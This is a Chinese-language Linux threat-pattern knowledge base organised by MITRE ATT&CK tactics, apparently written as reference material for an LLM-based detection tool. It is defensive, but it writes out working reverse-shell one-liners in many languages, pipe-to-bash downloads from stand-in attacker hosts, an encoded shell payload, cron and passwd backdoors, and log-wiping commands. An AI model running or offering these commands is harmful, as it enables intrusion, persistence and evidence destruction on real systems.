# Linux 威胁模式知识库

本文档整理常见的 Linux 安全威胁模式，作为 LLM 分析的参考知识库。

> ⚠️ **注意**：此知识库仅供参考，LLM 不应仅限于这些模式，需综合判断所有异常行为。

---

## 威胁分类框架

基于 MITRE ATT&CK 框架，按战术分类：

| 战术 | 英文 | 说明 |
|------|------|------|
| 持久化 | Persistence | 维持系统访问 |
| 命令与控制 | Command & Control | 与C2服务器通信 |
| 执行 | Execution | 执行恶意代码 |
| 权限提升 | Privilege Escalation | 获取更高权限 |
| 防御规避 | Defense Evasion | 躲避检测 |
| 发现 | Discovery | 探索系统环境 |
| 横向移动 | Lateral Movement | 扩散到其他系统 |
| 收集 | Collection | 收集目标数据 |
| 渗出 | Exfiltration | 窃取数据 |

---

## 1. 持久化 (Persistence, TA0003)

### 1.1 定时任务异常

**ATT&CK**: T1053.003 - Scheduled Task/Job: Cron

**关联模块**: `autorun`

**检测要点**:

| 位置 | 可疑特征 |
|------|----------|
| /etc/crontab | 包含 curl/wget/bash 执行远程脚本 |
| /etc/cron.d/ | 非标准的系统任务文件 |
| /etc/cron.hourly/ | 可疑的每小时执行脚本 |
| /var/spool/cron/ | 用户级别的可疑定时任务 |
| /etc/cron.deny | 文件为空（允许所有用户） |

**恶意模式示例**:

```bash
# 反弹 shell 定时任务
*/5 * * * * root bash -i >& /dev/tcp/10.0.0.1/4444 0>&1

# 下载执行脚本
* * * * * root curl http://evil.com/sh.sh | bash

# 挖矿程序
0 * * * * nobody /tmp/.hidden/xmrig --url pool.evil.com

# 隐藏执行
@reboot root /dev/shm/.script/.start
```

**正常模式参考**:
```bash
# 系统标准任务
01 * * * * root run-parts /etc/cron.hourly
0 4 * * * root /usr/sbin/logrotate
```

---

### 1.2 启动脚本异常

**ATT&CK**: T1037.004 - Boot or Logon Initialization Scripts: RC Scripts

**关联模块**: `autorun`

**检测要点**:

| 位置 | 可疑特征 |
|------|----------|
| /etc/rc.local | 执行可疑命令或脚本 |
| /etc/rc.d/rc.local | 与 rc.local 不一致 |
| /etc/init.d/ | 新增的非标准服务 |
| /etc/rc[0-6].d/ | 新增的 S 开头链接 |

**恶意模式示例**:

```bash
# rc.local 中的后门
#!/bin/bash
touch /var/lock/subsys/local
nohup /tmp/.backdoor &

# 启动反向代理
echo 511 > /proc/sys/net/core/somaxconn
/etc/.hidden/proxy start
```

---

### 1.3 服务异常

**ATT&CK**: T1543.002 - Create or Modify System Process: Systemd Service

**关联模块**: `autorun`, `process`

**检测要点**:
- 新增的 systemd 服务
- 服务执行可疑命令
- 服务以 root 权限运行可疑程序

---

### 1.4 SSH 后门

**ATT&CK**: T1098.004 - Account Manipulation: SSH Authorized Keys

**关联模块**: `system`（需检查 /root/.ssh/authorized_keys）

**检测要点**:
- 新增的 authorized_keys 条目
- 可疑的公钥来源
- 弱密钥或通用密钥

---

## 2. 命令与控制 (Command & Control, TA0011)

### 2.1 反弹 Shell

**ATT&CK**: T1071 - Application Layer Protocol

**关联模块**: `process`, `network`

**常见反弹 Shell 模式**:

```bash
# Bash TCP
bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'

# Bash UDP
bash -i >& /dev/udp/ATTACKER_IP/PORT 0>&1

# Netcat (传统)
nc -e /bin/sh ATTACKER_IP PORT
nc ATTACKER_IP PORT -e /bin/bash

# Netcat (无 -e)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP PORT >/tmp/f

# Socat
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:PORT

# Python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Perl
perl -e 'use Socket;$i="ATTACKER_IP";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# PHP
php -r '$sock=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'

# Ruby
ruby -rsocket -e'f=TCPSocket.open("ATTACKER_IP",PORT).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# OpenSSL 加密
mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect ATTACKER_IP:PORT > /tmp/s; rm /tmp/s
```

**网络特征**:
- 出站连接到非标准端口
- 长时间保持的 ESTABLISHED 连接
- 目标 IP 为已知的恶意 IP

---

### 2.2 端口转发/代理

**ATT&CK**: T1090 - Proxy

**关联模块**: `process`, `network`

**常见端口转发模式**:

```bash
# Socat 端口转发（常见于内网穿透）
socat TCP-LISTEN:8080,reuseaddr,fork TCP:TARGET_IP:8080

# Socat SOCKS 代理
socat TCP-LISTEN:1080,fork SOCKS4A:127.0.0.1:%h:%p,socksport=9050

# SSH 本地端口转发
ssh -L 8080:TARGET_IP:80 user@server

# SSH 远程端口转发
ssh -R 8080:localhost:80 user@server

# SSH 动态端口转发（SOCKS）
ssh -D 1080 user@server
```

**检测要点**:
- socat 进程的命令行参数
- SSH 隧道进程
- 监听端口与远程连接的对应关系

---

### 2.3 可疑网络连接

**ATT&CK**: T1071 - Application Layer Protocol

**关联模块**: `network`

**检测要点**:

| 特征 | 说明 |
|------|------|
| SYN_SENT 状态 | 可能被防火墙阻断的连接尝试 |
| 连接到高危端口 | 4444, 5555, 6666, 31337 等 |
| 连接到 Tor 节点 | 已知 Tor 出口/入口节点 IP |
| 连接到矿池 | 已知加密货币矿池地址 |
| 异常的 DNS 请求 | DGA 域名、随机子域名 |
| 长连接 | 持续时间异常的连接 |

**可疑端口列表**:

| 端口 | 常见用途 |
|------|----------|
| 4444 | Metasploit 默认 |
| 5555 | 常见后门 |
| 6666-6667 | IRC (常用于 C2) |
| 31337 | Elite/Backdoor |
| 12345 | NetBus |
| 27374 | SubSeven |

---

### 2.4 DNS 隧道

**ATT&CK**: T1071.004 - DNS

**关联模块**: `network`

**检测要点**:
- 大量异常长度的 DNS 查询
- 随机子域名请求
- TXT 记录请求异常

---

### 2.5 ICMP 隧道

**ATT&CK**: T1095 - Non-Application Layer Protocol

**关联模块**: `network`

**检测要点**:
- 异常大的 ICMP 包
- 高频率 ICMP 通信

---

## 3. 执行 (Execution, TA0002)

### 3.1 可疑进程

**ATT&CK**: T1059 - Command and Scripting Interpreter

**关联模块**: `process`

**检测要点**:

| 特征 | 说明 |
|------|------|
| 从 /tmp 执行 | /tmp/xxx, /tmp/.hidden/xxx |
| 从 /dev/shm 执行 | 内存执行，无磁盘痕迹 |
| 从 /var/tmp 执行 | 持久化临时目录 |
| 隐藏文件执行 | . 开头的可执行文件 |
| 乱码进程名 | 如 aGVsbG8, \x00\x01 |
| 高 CPU/内存 | 可能是挖矿程序 |
| 历史命令执行 | history -c 清除历史 |

**常见恶意进程名**:
```bash
kdevtmpfsi      # 挖矿恶意软件
kinsing         # 挖矿恶意软件
xmrig           # XMR 挖矿程序
masscan         # 扫描工具
kworkerds       # 伪装内核工作进程
```

---

### 3.2 脚本执行

**ATT&CK**: T1059.004 - Bash

**关联模块**: `process`

**可疑命令模式**:

```bash
# 下载执行
curl -s http://evil.com/sh.sh | bash
wget -qO- http://evil.com/sh.sh | bash

# 编码执行
echo "BASE64_ENCODED" | base64 -d | bash
eval $(echo "BASE64" | base64 -d)

# 混淆执行
$(echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC40LzEyMzQgMD4mMQ==" | base64 -d)

# 管道执行
curl http://evil.com/sh.sh | /bin/bash -s -- arg1 arg2
```

---

### 3.3 计划任务执行

**ATT&CK**: T1053.003 - Scheduled Task/Job: Cron

见 1.1 节

---

## 4. 权限提升 (Privilege Escalation, TA0004)

### 4.1 用户账户异常

**ATT&CK**: T1136 - Create Account

**关联模块**: `system/user`

**检测要点**:

| 特征 | 说明 |
|------|------|
| UID 0 用户 | /etc/passwd 中 UID 为 0 的非 root 用户 |
| 新增用户 | 最近创建的可疑账户 |
| 无密码账户 | 密码字段为空或 x |
| 可登录的系统账户 | 原本 nologin 的账户改为 bash |
| 可疑的 sudo 权限 | /etc/sudoers 中的异常配置 |

**恶意模式示例**:
```bash
# 创建 root 权限用户
hacker:x:0:0::/root:/bin/bash

# 无密码账户
backdoor::0:0::/root:/bin/bash

# sudoers 中的危险配置
hacker ALL=(ALL) NOPASSWD: ALL
```

---

### 4.2 SUID/SGID 异常

**ATT&CK**: T1548.001 - Abuse Elevation Control Mechanism: Setuid and Setgid

**关联模块**: `enum`（需检查 file_info.out）

**常见 SUID 提权程序**:
```bash
find / -perm -4000 2>/dev/null
```

**可被利用的 SUID 程序**:
- nmap (旧版本)
- vim
- less
- more
- find
- bash
- nano
- cp
- python
- perl

---

### 4.3 Sudo 配置异常

**ATT&CK**: T1548.003 - Abuse Elevation Control Mechanism: Sudo

**关联模块**: `system/user/sudoers`

**危险配置**:
```bash
# 无密码 sudo
user ALL=(ALL) NOPASSWD: ALL

# 可被利用的 sudo
user ALL=(ALL) /usr/bin/vim
user ALL=(ALL) /usr/bin/find
user ALL=(ALL) /usr/bin/python
```

---

### 4.4 内核漏洞利用

**ATT&CK**: T1068 - Exploitation for Privilege Escalation

**关联模块**: `system/kernel`

**检测要点**:
- Dirty COW 相关进程
- 内核模块异常
- 系统版本存在已知漏洞

---

## 5. 防御规避 (Defense Evasion, TA0005)

### 5.1 日志清除

**ATT&CK**: T1070 - Indicator Removal on Host

**关联模块**: `autorun/var/log`, `process`

**检测要点**:
- 日志文件为空或异常小
- 日志时间断层
- history 被清除
- auditd 被停止

**常见命令**:
```bash
history -c
echo "" > /var/log/secure
rm -f /var/log/wtmp
> ~/.bash_history
unset HISTFILE
```

---

### 5.2 隐藏文件

**ATT&CK**: T1564.001 - Hide Artifacts: Hidden Files and Directories

**关联模块**: `enum`, `process`

**检测要点**:
- . 开头的可执行文件
- /tmp、/dev/shm 中的隐藏目录
- 文件名包含空格或特殊字符

**常见位置**:
```bash
/tmp/.hidden/
/dev/shm/.cache/
/var/tmp/.systemd/
/root/.local/.bin/
```

---

### 5.3 进程隐藏

**ATT&CK**: T1564.003 - Hide Artifacts: Hiding Windows

**关联模块**: `process`, `system/kernel`

**检测要点**:
- 进程与 ps 输出不匹配
- 内核模块异常（rootkit）
- /proc 中缺失的进程目录

---

### 5.4 文件篡改

**ATT&CK**: T1228 - System Binary Proxy Execution

**关联模块**: `enum/rpm`

**检测要点**:
- RPM 验证失败（S.5....T.）
- 系统二进制被修改
- 文件哈希与预期不符

---

### 5.5 禁用安全工具

**ATT&CK**: T1562.001 - Impair Defenses: Disable or Modify Tools

**关联模块**: `process`, `command_not_found.out`

**检测要点**:
- lsof 被卸载
- auditd 被停止
- SELinux 被禁用
- 防火墙被关闭

---

## 6. 发现 (Discovery, TA0007)

### 6.1 系统信息收集

**ATT&CK**: T1082 - System Information Discovery

**关联模块**: `process`

**可疑命令序列**:
```bash
uname -a
cat /etc/passwd
id
whoami
ps aux
netstat -tunlp
```

**检测要点**:
- 短时间内执行大量信息收集命令
- 通过脚本自动化收集

---

### 6.2 网络信息收集

**ATT&CK**: T1046 - Network Service Discovery

**关联模块**: `process`, `network`

**可疑命令**:
```bash
netstat -tunlp
ss -tunlp
nmap -sP 10.0.0.0/24
arp -a
cat /etc/hosts
```

---

### 6.3 凭据收集

**ATT&CK**: T1003 - OS Credential Dumping

**关联模块**: `process`

**检测要点**:
- 读取 /etc/shadow
- 访问 .ssh 私钥
- 读取数据库配置文件

---

## 7. 横向移动 (Lateral Movement, TA0008)

### 7.1 SSH 横向

**ATT&CK**: T1021.004 - Remote Services: SSH

**关联模块**: `process`, `network`

**检测要点**:
- SSH 连接到内网其他主机
- scp 文件传输
- sshpass 使用

---

### 7.2 RDP/VNC

**ATT&CK**: T1021.001 - Remote Services: Remote Desktop Protocol

**关联模块**: `network`

**检测要点**:
- 3389 端口连接（RDP）
- 5900 端口连接（VNC）

---

## 8. 收集 (Collection, TA0009)

### 8.1 数据打包

**ATT&CK**: T1560 - Archive Collected Data

**关联模块**: `process`

**可疑命令**:
```bash
tar czf /tmp/data.tar.gz /home/
zip -r /tmp/data.zip /var/www/
```

---

### 8.2 屏幕截图

**ATT&CK**: T1113 - Screen Capture

**关联模块**: `process`

**检测要点**:
- import 命令（ImageMagick）
- xwd 命令
- 截图工具执行

---

## 9. 渗出 (Exfiltration, TA0010)

### 9.1 数据传输

**ATT&CK**: T1041 - Exfiltration Over C2 Channel

**关联模块**: `network`

**检测要点**:
- 大量数据出站
- 异常的文件上传
- 云存储 API 调用

---

### 9.2 DNS 渗出

**ATT&CK**: T1048.003 - Exfiltration Over Alternative Protocol: Exfiltration Over Unencrypted/Obfuscated Non-C2 Protocol

**关联模块**: `network`

**检测要点**:
- 异常的 DNS 查询频率
- 长域名查询（数据编码）

---

## 10. 挖矿恶意软件特征

### 10.1 常见挖矿进程

| 进程名 | 说明 |
|--------|------|
| xmrig | XMR 挖矿 |
| minerd | CPU 挖矿 |
| kdevtmpfsi | 恶意挖矿 |
| kinsing | 恶意挖矿 |
| crypto-pool | 挖矿池 |

### 10.2 常见矿池地址

```
pool.supportxmr.com
pool.minexmr.com
xmr.pool.minergate.com
stratum+tcp://pool.evil.com:3333
```

---

## 11. Webshell 特征

### 11.1 常见 Webshell 名称

```bash
shell.php
cmd.php
c99.php
r57.php
b374k.php
webshell.php
backdoor.php
```

### 11.2 Webshell 行为特征

- Web 服务器进程（www-data, apache）执行系统命令
- Web 目录下的可执行脚本
- 异常的 HTTP 请求模式

---

## 12. 勒索软件特征

### 12.1 行为特征

- 大量文件加密操作
- 删除备份文件
- 修改文件扩展名
- 留下勒索信文件

### 12.2 常见勒索信文件名

```
README_DECRYPT.txt
DECRYPT_INSTRUCTIONS.txt
!READ_ME!.txt
restore_files.txt
```

---

## 参考资料

- [MITRE ATT&CK](https://attack.mitre.org/)
- [LOLBAS Project](https://lolbas-project.github.io/)
- [GTFOBins](https://gtfobins.github.io/)
- [Malware Bazaar](https://bazaar.abuse.ch/)
